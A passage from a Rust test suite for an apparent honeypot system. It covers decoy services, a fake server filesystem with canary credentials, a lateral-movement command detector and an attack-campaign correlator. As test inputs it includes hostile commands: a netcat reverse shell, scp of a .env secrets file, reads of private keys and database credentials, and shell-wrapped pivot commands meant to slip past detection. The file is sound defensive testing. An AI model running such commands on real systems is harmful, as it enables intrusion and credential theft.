use std::net::{IpAddr, Ipv4Addr};

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;
use haldir_core::{
    ActorClass, ActorKey, AuditRecord, BuiltinResult, CanaryId, CanaryKind, ConfigError,
    ContainmentState, DecoyServicesConfig, HaldirConfig, KillChainLayer, KillChainStage,
    PassiveOnlySanitizer, VirtualFs, classify_audit_event, correlate_audit_records, correlate_linked_records,
    detect_lateral_movement_command,
};

fn make_audit(
    timestamp_ms: u64,
    ip: IpAddr,
    canary_id: Option<CanaryId>,
    canary_kind: Option<CanaryKind>,
    decision: &str,
    reason: &str,
) -> AuditRecord {
    AuditRecord {
        timestamp_ms,
        actor: ActorKey::Ip(ip),
        actor_class: ActorClass::HumanAttacker,
        containment: ContainmentState::Monitored,
        offense_count: 1,
        canary_id,
        canary_kind,
        action: None,
        decision: decision.to_owned(),
        shadow_mode: false,
        reason: reason.to_owned(),
    }
}

#[test]
fn test_decoy_services_config_defaults_validation_and_multi_service_toml() {
    let default_cfg = HaldirConfig::default();
    assert_eq!(
        default_cfg.decoy_services,
        DecoyServicesConfig {
            enabled: false,
            redis_listen_addr: None,
            mysql_listen_addr: None,
            postgres_listen_addr: None,
            elasticsearch_listen_addr: None,
            max_connections: 64,
            max_connections_per_ip: 8,
            idle_timeout_secs: 15,
        }
    );
    assert!(default_cfg.validate().is_ok());

    // Omitting [decoy_services] remains opt-in off.
    let minimal = HaldirConfig::from_toml("mode = \"standalone\"\n").expect("valid minimal toml");
    assert!(!minimal.decoy_services.enabled);

    // Enabled with no listener addresses must fail closed with the exact reason.
    assert_eq!(
        HaldirConfig::from_toml("[decoy_services]\nenabled = true\n"),
        Err(ConfigError::InvalidValue {
            field: "decoy_services",
            reason: "at least one listener address must be set when decoy_services.enabled = true",
        })
    );

    // Blank listener addresses and zero resource caps must fail closed.
    for invalid in [
        "[decoy_services]\nredis_listen_addr = \"\"\n",
        "[decoy_services]\nmysql_listen_addr = \"   \"\n",
        "[decoy_services]\nelasticsearch_listen_addr = \"\"\n",
        "[decoy_services]\nmax_connections = 0\n",
        "[decoy_services]\nmax_connections_per_ip = 0\n",
        "[decoy_services]\nidle_timeout_secs = 0\n",
        "[decoy_services]\nunknown_option = true\n",
    ] {
        assert!(
            HaldirConfig::from_toml(invalid).is_err(),
            "expected config failure for: {invalid:?}"
        );
    }

    // Valid multi-service configuration.
    let multi = HaldirConfig::from_toml(
        r#"
[decoy_services]
enabled = true
redis_listen_addr = "127.0.0.1:6379"
mysql_listen_addr = "127.0.0.1:3306"
elasticsearch_listen_addr = "127.0.0.1:9200"
max_connections = 128
max_connections_per_ip = 16
idle_timeout_secs = 20
"#,
    )
    .expect("valid multi-service decoy config");
    assert!(multi.decoy_services.enabled);
    assert_eq!(
        multi.decoy_services.redis_listen_addr.as_deref(),
        Some("127.0.0.1:6379")
    );
    assert_eq!(
        multi.decoy_services.mysql_listen_addr.as_deref(),
        Some("127.0.0.1:3306")
    );
    assert_eq!(
        multi.decoy_services.elasticsearch_listen_addr.as_deref(),
        Some("127.0.0.1:9200")
    );
    assert_eq!(multi.decoy_services.max_connections, 128);
    assert_eq!(multi.decoy_services.max_connections_per_ip, 16);
    assert_eq!(multi.decoy_services.idle_timeout_secs, 20);
}

#[test]
fn test_rich_ubuntu_vfs_files_and_passive_sanitizer() {
    let mut vfs = VirtualFs::with_ubuntu_seed("CANARY_DB_SECRET_999", "SEMANTIC_NONCE_4242");
    let mut cwd = "/home/deploy".to_owned();

    let hosts = vfs.read_file("/etc/hosts").expect("/etc/hosts exists");
    for expected in [
        "127.0.0.1 localhost",
        "10.240.0.8 prod-app-01.internal prod-app-01",
        "10.240.0.12 prod-db-01.internal prod-db-01",
        "10.240.0.15 vault-01.internal vault",
        "10.240.0.21 k8s-ctrl-01.internal k8s-ctrl-01",
        "10.240.0.30 redis-prod-01.internal redis-prod-01",
    ] {
        assert!(hosts.contains(expected), "missing host entry: {expected}");
    }

    let ssh_cfg = vfs
        .read_file("/home/deploy/.ssh/config")
        .expect("/home/deploy/.ssh/config exists");
    assert!(ssh_cfg.contains("Host prod-db-01"));
    assert!(ssh_cfg.contains("Host vault-01"));
    assert!(ssh_cfg.contains("Host k8s-ctrl-01"));
    assert!(ssh_cfg.contains("IdentityFile /home/deploy/.ssh/deploy_prod.key"));

    let decoy_key = vfs
        .read_file("/home/deploy/.ssh/deploy_prod.key")
        .expect("/home/deploy/.ssh/deploy_prod.key exists");
    assert!(decoy_key.starts_with("-----BEGIN OPENSSH PRIVATE KEY-----\n"));
    assert!(decoy_key.ends_with("-----END OPENSSH PRIVATE KEY-----\n"));
    assert!(!decoy_key.to_ascii_lowercase().contains("haldir"));
    assert!(!decoy_key.to_ascii_lowercase().contains("decoy"));

    // Base64-decode PEM payload and verify valid OpenSSH Ed25519 framing with zero brand/decoy strings.
    let b64_body: String = decoy_key
        .lines()
        .filter(|line| !line.starts_with("-----"))
        .collect();
    let decoded_key = BASE64_STANDARD
        .decode(&b64_body)
        .expect("deploy_prod.key must contain strictly valid Base64");
    assert!(decoded_key.starts_with(b"openssh-key-v1\0"));
    assert!(decoded_key.windows(11).any(|w| w == b"ssh-ed25519"));
    assert!(decoded_key.windows(18).any(|w| w == b"deploy@prod-app-01"));
    assert!(
        !decoded_key.windows(6).any(|w| w.eq_ignore_ascii_case(b"haldir")),
        "decoded OpenSSH key leaked 'haldir'"
    );
    assert!(
        !decoded_key.windows(5).any(|w| w.eq_ignore_ascii_case(b"decoy")),
        "decoded OpenSSH key leaked 'decoy'"
    );

    // Deterministic per nonce, unique across distinct nonces.
    let vfs_same = VirtualFs::with_ubuntu_seed("CANARY_DB_SECRET_999", "SEMANTIC_NONCE_4242");
    let vfs_diff = VirtualFs::with_ubuntu_seed("CANARY_DB_SECRET_999", "SEMANTIC_NONCE_9999");
    assert_eq!(vfs_same.read_file("/home/deploy/.ssh/deploy_prod.key"), Some(decoy_key));
    assert_ne!(vfs_diff.read_file("/home/deploy/.ssh/deploy_prod.key"), Some(decoy_key));

    let db_yml = vfs
        .read_file("/srv/app/config/database.yml")
        .expect("/srv/app/config/database.yml exists");
    assert!(db_yml.contains("host: prod-db-01.internal"));
    assert!(db_yml.contains("password: CANARY_DB_SECRET_999"));
    assert!(db_yml.contains("redis://redis-prod-01.internal:6379/"));
    let readme = vfs.read_file("/srv/app/README.md").expect("/srv/app/README.md exists");
    assert!(readme.contains("SEMANTIC_NONCE_4242"));

    // Every seeded file must pass PassiveOnlySanitizer cleanly.
    for path in [
        "/etc/hosts",
        "/etc/hostname",
        "/etc/os-release",
        "/etc/passwd",
        "/var/log/auth.log",
        "/home/deploy/.bashrc",
        "/home/deploy/.ssh/config",
        "/home/deploy/.ssh/deploy_prod.key",
        "/srv/app/.env",
        "/srv/app/README.md",
        "/srv/app/config/database.yml",
    ] {
        let content = vfs.read_file(path).expect("seeded file exists");
        PassiveOnlySanitizer::sanitize(content, "")
            .unwrap_or_else(|e| panic!("seeded file {path} failed PassiveOnlySanitizer: {e}"));
    }

    // `ls -la /home/deploy/.ssh` must also pass PassiveOnlySanitizer (critical for haldir-ssh).
    let BuiltinResult::Handled(ls_ssh) = vfs.execute_builtin(&mut cwd, "ls -la /home/deploy/.ssh")
    else {
        panic!("ls /home/deploy/.ssh must be handled");
    };
    assert_eq!(ls_ssh.exit_code, 0);
    assert!(ls_ssh.stdout.contains("config"));
    assert!(ls_ssh.stdout.contains("deploy_prod.key"));
    PassiveOnlySanitizer::sanitize(&ls_ssh.stdout, "").expect("ls .ssh passes sanitizer");
}

#[test]
fn test_os_and_passive_lateral_movement_builtins_and_detector() {
    let mut vfs = VirtualFs::with_ubuntu_seed("CANARY_DB_SECRET_999", "SEMANTIC_NONCE_4242");
    let mut cwd = "/home/deploy".to_owned();

    let run = |vfs: &mut VirtualFs, cwd: &mut String, cmd: &str| {
        let BuiltinResult::Handled(out) = vfs.execute_builtin(cwd, cmd) else {
            panic!("command `{cmd}` must be handled by Tier-0 OS builtin");
        };
        PassiveOnlySanitizer::sanitize(&out.stdout, "")
            .unwrap_or_else(|e| panic!("stdout of `{cmd}` failed sanitizer: {e}"));
        PassiveOnlySanitizer::sanitize(&out.stderr, "")
            .unwrap_or_else(|e| panic!("stderr of `{cmd}` failed sanitizer: {e}"));
        out
    };

    let host = run(&mut vfs, &mut cwd, "hostname");
    assert_eq!(host.exit_code, 0);
    assert_eq!(host.stdout, "prod-app-01\n");

    let sudo_l = run(&mut vfs, &mut cwd, "sudo -l");
    assert_eq!(sudo_l.exit_code, 0);
    assert!(sudo_l.stdout.contains("NOPASSWD: /usr/bin/systemctl status app"));

    let sudo_other = run(&mut vfs, &mut cwd, "sudo id");
    assert_eq!(sudo_other.exit_code, 1);
    assert!(sudo_other.stderr.ends_with("sudo: a password is required\n"));

    for net_cmd in ["ss -tanp", "netstat -antp"] {
        let out = run(&mut vfs, &mut cwd, net_cmd);
        assert_eq!(out.exit_code, 0);
        assert!(out.stdout.contains("10.240.0.12:5432"));
        assert!(out.stdout.contains("10.240.0.30:6379"));
        assert!(out.stdout.contains("10.240.0.15:8200"));
    }

    let ip_a = run(&mut vfs, &mut cwd, "ip addr");
    assert_eq!(ip_a.exit_code, 0);
    assert!(ip_a.stdout.contains("10.240.0.8/24"));
    assert!(ip_a.stdout.contains("127.0.0.1/8"));

    let ip_r = run(&mut vfs, &mut cwd, "ip route");
    assert_eq!(ip_r.exit_code, 0);
    assert!(ip_r.stdout.contains("default via 10.240.0.1 dev eth0"));

    // Passive lateral-movement builtins (including adversarial arguments).
    let ssh_db = run(&mut vfs, &mut cwd, "ssh prod-db-01");
    assert_ne!(ssh_db.exit_code, 0);
    assert!(ssh_db.stderr.contains("dbadmin@10.240.0.12: Permission denied"));

    let ssh_adv = run(&mut vfs, &mut cwd, "ssh http://evil.example");
    assert_ne!(ssh_adv.exit_code, 0);

    let scp_vault = run(&mut vfs, &mut cwd, "scp /srv/app/.env vault-01:/tmp/");
    assert_ne!(scp_vault.exit_code, 0);
    assert!(scp_vault.stderr.contains("ops@10.240.0.15: Permission denied"));

    let psql_db = run(&mut vfs, &mut cwd, "psql -h prod-db-01.internal -U billing_ro");
    assert_ne!(psql_db.exit_code, 0);
    assert!(psql_db.stderr.contains("10.240.0.12"));
    assert!(psql_db.stderr.contains("billing_ro"));

    let mysql_db = run(&mut vfs, &mut cwd, "mysql -h 10.240.0.12 -u root -p");
    assert_ne!(mysql_db.exit_code, 0);
    assert!(mysql_db.stderr.contains("ERROR 1045 (28000)"));

    // Adversarial usernames that collide with sanitizer patterns must still yield passive-safe output.
    let mysql_adv = run(&mut vfs, &mut cwd, "mysql -u id_ed25519");
    assert_ne!(mysql_adv.exit_code, 0);
    assert!(mysql_adv.stderr.contains("'root'@'10.240.0.8'"));

    let psql_adv = run(&mut vfs, &mut cwd, "psql -U id_rsa");
    assert_ne!(psql_adv.exit_code, 0);
    assert!(psql_adv.stderr.contains("billing_ro"));

    let redis_out = run(&mut vfs, &mut cwd, "redis-cli -h redis-prod-01.internal info");
    assert_ne!(redis_out.exit_code, 0);
    assert!(redis_out.stderr.contains("NOAUTH Authentication required."));

    let nc_db = run(&mut vfs, &mut cwd, "nc -zv 10.240.0.12 5432");
    assert_ne!(nc_db.exit_code, 0);
    assert!(nc_db.stderr.contains("10.240.0.12 port 5432"));

    let nc_adv = run(&mut vfs, &mut cwd, "nc -e /bin/sh 10.240.0.12 4444");
    assert_ne!(nc_adv.exit_code, 0);

    // Lateral movement command detector precision.
    for (cmd, expected) in [
        ("ssh prod-db-01", Some("ssh_pivot")),
        ("/usr/bin/scp /tmp/a vault-01:/tmp/", Some("ssh_pivot")),
        ("cd /srv/app && ssh -i /home/deploy/.ssh/deploy_prod.key prod-db-01", Some("ssh_pivot")),
        ("psql -h prod-db-01.internal -U billing_ro", Some("db_pivot")),
        ("mysql -u root -p", Some("db_pivot")),
        ("redis-cli -h redis-prod-01.internal ping", Some("redis_pivot")),
        ("nc -zv 10.240.0.12 5432", Some("net_pivot")),
        ("sudo -l", Some("sudo_enum")),
        ("cat /srv/app/config/database.yml", Some("credential_harvest")),
        ("cat /home/deploy/.ssh/deploy_prod.key", Some("credential_harvest")),
        ("cat /home/deploy/.ssh/id_ed25519_prod", Some("credential_harvest")),
        ("cat /home/deploy/.ssh/config", Some("credential_harvest")),
        ("cat /etc/hosts", Some("credential_harvest")),
        ("ls -la", None),
        ("pwd", None),
        ("whoami", None),
        ("cat /srv/app/README.md", None),
        ("grep ssh /var/log/auth.log", None),
        ("echo mysql status ok", None),
        // Quoted separators do not start a command...
        ("grep -E \"ssh|nc\" /var/log/auth.log", None),
        ("grep 'foo|scp' x", None),
        ("echo \"a; sudo b\"", None),
        ("echo a\\; sudo b", None),
        ("grep 'a|b' x | ssh prod-db-01", Some("ssh_pivot")),
        // ...unless a shell or wrapper runs the quoted text, or the quotes never close.
        ("sh -c 'cd /tmp; ssh prod-db-01'", Some("ssh_pivot")),
        ("/bin/bash -c \"id && sudo -l\"", Some("sudo_enum")),
        ("sudo sh -c 'nc 10.240.0.12 1'", Some("sudo_enum")),
        ("env sh -c 'id;nc 10.240.0.12 1'", Some("net_pivot")),
        ("echo \"$(cd /tmp; ssh prod-db-01)\"", Some("ssh_pivot")),
        ("echo 'cd /tmp; ssh prod-db-01' | bash", Some("ssh_pivot")),
        ("echo 'id; nc 10.240.0.12 1' | tee /tmp/x | /bin/sh -s", Some("net_pivot")),
        ("LC_ALL=C exec bash -c 'id; ssh prod-db-01'", Some("ssh_pivot")),
        ("find /tmp -exec sh -c 'cd /; ssh prod-db-01' {} +", Some("ssh_pivot")),
        ("su root -c 'id; nc 10.240.0.12 1'", Some("net_pivot")),
        ("sh -c 'id; nc 10.240.0.12 1; ssh prod-db-01'", Some("net_pivot")),
        ("env | grep -E \"ssh|nc\"", None),
        ("grep 'foo|scp' x; bash run.sh", None),
        ("grep 'foo|scp' x || bash run.sh", None),
        ("echo \"x; ssh prod-db-01", Some("ssh_pivot")),
    ] {
        assert_eq!(
            detect_lateral_movement_command(cmd),
            expected,
            "unexpected lateral-movement classification for `{cmd}`"
        );
    }
}

#[test]
fn test_correlator_classification_multi_layer_and_cross_ip_canary_replay() {
    let ip_a = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10));
    let ip_a_mapped: IpAddr = "::ffff:198.51.100.10".parse().expect("mapped v6");
    let ip_b = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 55));
    let ip_noise = IpAddr::V4(Ipv4Addr::new(192, 0, 2, 77));

    // Verify per-event classification across all 6 layers and 5 stages.
    assert_eq!(
        classify_audit_event(&make_audit(1, ip_a, None, None, "deny_blocked", "kernel_canary_tripped")),
        (KillChainLayer::KernelTetragon, KillChainStage::KernelPostExploit)
    );
    assert_eq!(
        classify_audit_event(&make_audit(2, ip_a, None, None, "serve_decoy", "decoy_service:redis")),
        (KillChainLayer::DecoyService, KillChainStage::CredentialHarvest)
    );
    assert_eq!(
        classify_audit_event(&make_audit(3, ip_a, None, None, "serve_decoy", "internal_api:/admin/api/users")),
        (KillChainLayer::InternalApiDecoy, KillChainStage::Recon)
    );
    assert_eq!(
        classify_audit_event(&make_audit(4, ip_a, None, Some(CanaryKind::SshPubKey), "deny_blocked", "hard_canary_tripped")),
        (KillChainLayer::SshHoneypot, KillChainStage::CredentialHarvest)
    );
    assert_eq!(
        classify_audit_event(&make_audit(5, ip_a, None, None, "serve_decoy", "lateral_movement:ssh_pivot")),
        (KillChainLayer::SshHoneypot, KillChainStage::LateralMovement)
    );
    assert_eq!(
        classify_audit_event(&make_audit(6, ip_a, None, None, "serve_tarpit", "waf_detection:sqli")),
        (KillChainLayer::ZeroRuleWaf, KillChainStage::Exploitation)
    );
    assert_eq!(
        classify_audit_event(&make_audit(
            61,
            ip_a,
            Some(CanaryId([0x44; 8])),
            Some(CanaryKind::SemanticNonce),
            "tarpit",
            "zero_rule_waf:syntactic_sqli:sqli:boolean_tautology:query",
        )),
        (KillChainLayer::ZeroRuleWaf, KillChainStage::Exploitation)
    );
    assert_eq!(
        classify_audit_event(&make_audit(7, ip_a, None, Some(CanaryKind::BearerToken), "deny_blocked", "hard_canary_tripped")),
        (KillChainLayer::HttpCanary, KillChainStage::CredentialHarvest)
    );
    assert_eq!(
        classify_audit_event(&make_audit(8, ip_a, None, Some(CanaryKind::Route), "serve_tarpit", "hard_canary_tripped")),
        (KillChainLayer::HttpCanary, KillChainStage::Recon)
    );

    // 1. Single-layer noise produces 0 campaigns.
    let noise = vec![
        make_audit(100, ip_noise, Some(CanaryId([1; 8])), Some(CanaryKind::Route), "serve_tarpit", "hard_canary_tripped"),
        make_audit(200, ip_noise, Some(CanaryId([2; 8])), Some(CanaryKind::BearerToken), "deny_blocked", "hard_canary_tripped"),
        make_audit(300, ip_b, None, None, "serve_tarpit", "waf_detection:sqli"),
        make_audit(400, ip_b, None, None, "serve_tarpit", "waf_alert:crs:xss:941100"),
    ];
    assert!(correlate_audit_records(&[]).is_empty());
    assert!(correlate_audit_records(&noise).is_empty());

    // 2. Same IP (including IPv4-mapped IPv6) traversing 4 layers -> critical CoordinatedCampaign.
    let four_layer = vec![
        make_audit(1_000, ip_a, Some(CanaryId([0xaa; 8])), Some(CanaryKind::Route), "serve_tarpit", "hard_canary_tripped"),
        make_audit(2_000, ip_a_mapped, None, None, "serve_tarpit", "waf_detection:sqli"),
        make_audit(3_000, ip_a, None, None, "serve_decoy", "lateral_movement:ssh_pivot"),
        make_audit(4_000, ip_a, Some(CanaryId([0xbb; 8])), None, "serve_decoy", "decoy_service:mysql"),
    ];
    let campaigns = correlate_audit_records(&four_layer);
    assert_eq!(campaigns.len(), 1);
    let c = &campaigns[0];
    assert_eq!(c.severity, "critical");
    assert_eq!(c.campaign_id.len(), 16);
    assert_eq!(c.actor_ips, vec!["198.51.100.10".to_owned()]);
    assert_eq!(
        c.layers,
        vec![
            KillChainLayer::HttpCanary,
            KillChainLayer::ZeroRuleWaf,
            KillChainLayer::SshHoneypot,
            KillChainLayer::DecoyService,
        ]
    );
    assert_eq!(c.event_count, 4);
    assert_eq!(c.first_seen_ms, 1_000);
    assert_eq!(c.last_seen_ms, 4_000);

    // Deterministic campaign_id across reversed input order.
    let mut reversed = four_layer.clone();
    reversed.reverse();
    assert_eq!(correlate_audit_records(&reversed), campaigns);

    // 3. Cross-IP stolen canary replay: IP A harvests canary on DecoyService, IP B replays on HttpCanary.
    let stolen_id = CanaryId([0xde, 0xad, 0xbe, 0xef, 0x01, 0x23, 0x45, 0x67]);
    let cross_ip = vec![
        make_audit(10_000, ip_a, Some(stolen_id), None, "serve_decoy", "decoy_service:redis"),
        make_audit(20_000, ip_b, Some(stolen_id), Some(CanaryKind::BearerToken), "deny_blocked", "hard_canary_tripped"),
        // Plus a 2-layer non-kernel campaign from ip_noise -> "high" severity, sorted after critical.
        make_audit(30_000, ip_noise, None, Some(CanaryKind::Route), "serve_tarpit", "hard_canary_tripped"),
        make_audit(31_000, ip_noise, None, None, "serve_decoy", "internal_api:/internal/config"),
    ];
    let mixed = correlate_audit_records(&cross_ip);
    assert_eq!(mixed.len(), 2);
    assert_eq!(mixed[0].severity, "critical");
    assert_eq!(
        mixed[0].actor_ips,
        vec!["198.51.100.10".to_owned(), "203.0.113.55".to_owned()]
    );
    assert_eq!(mixed[0].linked_canary_ids, vec!["deadbeef01234567".to_owned()]);
    assert_eq!(
        mixed[0].layers,
        vec![KillChainLayer::HttpCanary, KillChainLayer::DecoyService]
    );
    assert_eq!(mixed[1].severity, "high");
    assert_eq!(mixed[1].actor_ips, vec!["192.0.2.77".to_owned()]);

    // 4. KernelTetragon + another layer -> "critical" severity even with 2 layers.
    let kernel_chain = vec![
        make_audit(40_000, ip_noise, None, Some(CanaryKind::Route), "serve_tarpit", "hard_canary_tripped"),
        make_audit(41_000, ip_noise, None, None, "deny_blocked", "tetragon:process_kprobe"),
    ];
    let kc = correlate_audit_records(&kernel_chain);
    assert_eq!(kc.len(), 1);
    assert_eq!(kc[0].severity, "critical");
    assert_eq!(
        kc[0].layers,
        vec![KillChainLayer::HttpCanary, KillChainLayer::KernelTetragon]
    );
    assert_eq!(
        kc[0].stages,
        vec![KillChainStage::Recon, KillChainStage::KernelPostExploit]
    );

    // 5. Unrelated IPs hitting the same Zero-Rule WAF signature or single decoy endpoint
    //    MUST NOT false-merge into a fake "critical" cross-IP campaign!
    let shared_waf_rule_id = CanaryId([0x55; 8]);
    let same_waf_rule_two_ips = vec![
        make_audit(
            50_000,
            ip_a,
            Some(shared_waf_rule_id),
            Some(CanaryKind::SemanticNonce),
            "tarpit",
            "zero_rule_waf:syntactic_sqli:sqli:boolean_tautology:query",
        ),
        make_audit(
            50_500,
            ip_b,
            Some(shared_waf_rule_id),
            Some(CanaryKind::SemanticNonce),
            "tarpit",
            "zero_rule_waf:syntactic_sqli:sqli:boolean_tautology:query",
        ),
    ];
    assert!(
        correlate_audit_records(&same_waf_rule_two_ips).is_empty(),
        "two unrelated IPs triggering the same WAF rule must not create a campaign"
    );

    let shared_decoy_id = CanaryId([0x66; 8]);
    let same_internal_api_two_ips = vec![
        make_audit(
            51_000,
            ip_a,
            Some(shared_decoy_id),
            Some(CanaryKind::ApiKey),
            "internal_api_decoy",
            "internal_api:/admin/api/users",
        ),
        make_audit(
            51_500,
            ip_b,
            Some(shared_decoy_id),
            Some(CanaryKind::ApiKey),
            "internal_api_decoy",
            "internal_api:/admin/api/users",
        ),
    ];
    assert!(
        correlate_audit_records(&same_internal_api_two_ips).is_empty(),
        "two unrelated IPs probing the same internal API decoy must not create a campaign"
    );

    let shared_redis_id = CanaryId([0x77; 8]);
    let same_redis_ping_two_ips = vec![
        make_audit(
            52_000,
            ip_a,
            Some(shared_redis_id),
            Some(CanaryKind::AwsAccessKey),
            "decoy_service",
            "decoy_service:redis:ping",
        ),
        make_audit(
            52_500,
            ip_b,
            Some(shared_redis_id),
            Some(CanaryKind::AwsAccessKey),
            "decoy_service",
            "decoy_service:redis:ping",
        ),
    ];
    assert!(
        correlate_audit_records(&same_redis_ping_two_ips).is_empty(),
        "two unrelated IPs sending Redis PING must not create a campaign"
    );

    // Even when IP B also triggers a second layer (WAF), IP A (who only probed /admin/api/users)
    // must NOT be falsely merged into IP B's campaign!
    let mut asymmetric = same_internal_api_two_ips;
    asymmetric.push(make_audit(
        53_000,
        ip_b,
        Some(shared_waf_rule_id),
        Some(CanaryKind::SemanticNonce),
        "tarpit",
        "zero_rule_waf:syntactic_xss:xss:script_tag:query",
    ));
    let asym_campaigns = correlate_audit_records(&asymmetric);
    assert_eq!(asym_campaigns.len(), 1);
    assert_eq!(asym_campaigns[0].severity, "high");
    assert_eq!(asym_campaigns[0].actor_ips, vec!["203.0.113.55".to_owned()]);
}

const PEER_TAG: &str = "[peer:0011223344556677] ";

#[test]
fn copies_of_a_ban_and_operator_bans_are_not_a_second_layer() {
    let ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9));
    let waf = make_audit(1_000, ip, None, None, "tarpit", "zero_rule_waf:syntactic_sqli:sqli:boolean_tautology:query");
    let bookkeeping = [
        ("peer_synced", "peer_sync:0011223344556677:drop_ip"),
        ("peer_synced", "[peer:0011223344556677] peer_sync:0011223344556677:drop_ip"),
        ("peer_anti_entropy", "peer_anti_entropy:0011223344556677:tarpit_ip"),
        ("peer_anti_entropy", "[peer:0011223344556677] peer_anti_entropy:0011223344556677:tarpit_ip"),
        ("deny_blocked", "operator_ban_cidr:198.51.100.9/32"),
        ("deny_blocked", "[peer:0011223344556677] operator_ban_cidr:198.51.100.9/32"),
    ];
    for (decision, reason) in bookkeeping {
        let copy = make_audit(2_000, ip, None, None, decision, reason);
        assert_eq!(correlate_audit_records(&[waf.clone(), copy.clone()]), Vec::new(), "{reason}");
        assert_eq!(correlate_audit_records(&[copy.clone(), waf.clone()]), Vec::new(), "{reason}");
        assert_eq!(correlate_audit_records(&[copy]), Vec::new(), "{reason}");
    }

    // A real two-layer attacker is still reported, without the copies.
    let mut real = vec![waf, make_audit(1_500, ip, None, None, "serve_decoy", "internal_api:/internal/config")];
    let expected = correlate_audit_records(&real);
    real.extend(bookkeeping.map(|(decision, reason)| make_audit(9_000, ip, None, None, decision, reason)));
    let campaigns = correlate_audit_records(&real);
    assert_eq!(campaigns, expected);
    assert_eq!(campaigns.len(), 1);
    assert_eq!(campaigns[0].event_count, 2);
    assert_eq!(campaigns[0].layers, vec![KillChainLayer::ZeroRuleWaf, KillChainLayer::InternalApiDecoy]);
}

#[test]
fn a_client_cannot_hide_its_event_by_naming_an_operator_ban_in_the_path() {
    let ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9));
    let campaigns = correlate_audit_records(&[
        make_audit(1_000, ip, None, None, "tarpit", "waf_alert:coraza:lfi:930130:/operator_ban_cidr:x"),
        make_audit(2_000, ip, None, None, "decoy_service", "decoy_service:redis:ping"),
    ]);
    assert_eq!(campaigns.len(), 1);
    assert_eq!(campaigns[0].event_count, 2);
}

#[test]
fn text_chosen_by_the_client_does_not_select_the_layer() {
    let ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9));
    let waf = (KillChainLayer::ZeroRuleWaf, KillChainStage::Exploitation);
    let decoy = (KillChainLayer::DecoyService, KillChainStage::CredentialHarvest);
    let mut wrong = Vec::new();
    for (reason, expected) in [
        ("waf_alert:coraza:lfi:930130:/.ssh/id_rsa", waf),
        ("waf_alert:coraza:lfi:930130:/proc/sys/kernel/hostname", waf),
        ("waf_alert:coraza:lfi:930130:/decoy_service:x", waf),
        ("waf_alert:coraza:lfi:930130:/edge_sentinel:x", waf),
        ("waf_alert:coraza:lfi:930130:/internal_api:x", waf),
        ("waf_alert:coraza:lfi:930130:/response_dlp:x", waf),
        ("shadow_waf_alert:coraza:lfi:930130:/.ssh/id_rsa", waf),
        ("allowlisted_exploit_trap:shell_command", waf),
        ("decoy_service:redis:get:kernel", decoy),
        ("decoy_service:redis:get:lateral_movement", decoy),
        ("internal_api:/internal/config", (KillChainLayer::InternalApiDecoy, KillChainStage::Recon)),
        ("lateral_movement:ssh_pivot", (KillChainLayer::SshHoneypot, KillChainStage::LateralMovement)),
        ("kernel_canary_tripped (rule=x binary=/decoy_service:x)", (KillChainLayer::KernelTetragon, KillChainStage::KernelPostExploit)),
    ] {
        for text in [reason.to_owned(), format!("{PEER_TAG}{reason}")] {
            let got = classify_audit_event(&make_audit(1, ip, None, None, "tarpit", &text));
            if got != expected {
                wrong.push((text, got));
            }
        }
    }
    assert_eq!(wrong, Vec::new());
}

#[test]
fn scanner_paths_behind_a_waf_are_one_layer_and_do_not_join_strangers() {
    let ip_a = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9));
    let ip_b = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 55));
    let rule = Some(CanaryId([0x31; 8]));
    let kind = Some(CanaryKind::SemanticNonce);
    let alert = |ts, ip, path: &str| {
        make_audit(ts, ip, rule, kind, "tarpit", &format!("waf_alert:coraza:lfi:930130:{path}"))
    };
    let one_scanner =
        [alert(1, ip_a, "/.env"), alert(2, ip_a, "/.ssh/id_rsa"), alert(3, ip_a, "/proc/sys/kernel/hostname")];
    assert_eq!(correlate_audit_records(&one_scanner), Vec::new());

    let two_strangers = [alert(1, ip_a, "/.ssh/id_rsa"), alert(2, ip_b, "/app/Kernel.php")];
    assert_eq!(correlate_audit_records(&two_strangers), Vec::new());

    let redis = [
        make_audit(1, ip_a, None, None, "decoy_service", "decoy_service:redis:ping"),
        make_audit(2, ip_a, None, None, "decoy_service", "decoy_service:redis:get:kernel"),
    ];
    assert_eq!(correlate_audit_records(&redis), Vec::new());
}

#[test]
fn a_campaign_is_summed_up_by_who_took_part_and_what_was_touched() {
    let ip = |last: u8| IpAddr::V4(Ipv4Addr::new(198, 51, 100, last));
    let stolen = Some(CanaryId([7; 8]));
    let summary = |records: &[AuditRecord]| {
        let campaigns = correlate_audit_records(records);
        assert_eq!(campaigns.len(), 1, "{campaigns:?}");
        campaigns[0].summary.clone()
    };
    let alone = [
        make_audit(1_000, ip(1), None, Some(CanaryKind::Route), "serve_tarpit", "hard_canary_tripped"),
        make_audit(2_000, ip(1), None, None, "serve_decoy", "decoy_service:mysql"),
    ];
    assert_eq!(
        summary(&alone),
        "multi-layer campaign from 198.51.100.1 across 2 layers (http_canary -> decoy_service) (2 events)"
    );
    // Four addresses, linked in whichever order they come.
    let mut together: Vec<AuditRecord> = (1..=4)
        .map(|n| {
            let reason = if n == 2 { "decoy_service:redis" } else { "hard_canary_tripped" };
            make_audit(1_000 * u64::from(n), ip(n), stolen, Some(CanaryKind::BearerToken), "deny_blocked", reason)
        })
        .collect();
    let expected = "cross-IP coordinated campaign across 4 actors and 2 layers (http_canary -> decoy_service) linked by 1 canary(s) (4 events)";
    assert_eq!(summary(&together), expected);
    together.reverse();
    assert_eq!(summary(&together), expected);
    // Two readers of the same key: everybody gets it there, so it says nothing about who used it.
    together.push(make_audit(9_000, ip(5), stolen, Some(CanaryKind::BearerToken), "decoy_service", "decoy_service:redis"));
    assert_eq!(correlate_audit_records(&together), Vec::new());
}

/// Who takes a key and who uses it leave events with different canaries.
#[test]
fn a_key_that_went_from_one_address_to_another_links_them() {
    let ip = |last: u8| IpAddr::V4(Ipv4Addr::new(198, 51, 100, last));
    let events = [
        make_audit(1_000, ip(1), Some(CanaryId([1; 8])), Some(CanaryKind::SemanticNonce), "serve_tarpit", "exploit_trap:secret_file_probe"),
        make_audit(2_000, ip(2), Some(CanaryId([2; 8])), Some(CanaryKind::BearerToken), "deny_blocked", "hard_canary_tripped"),
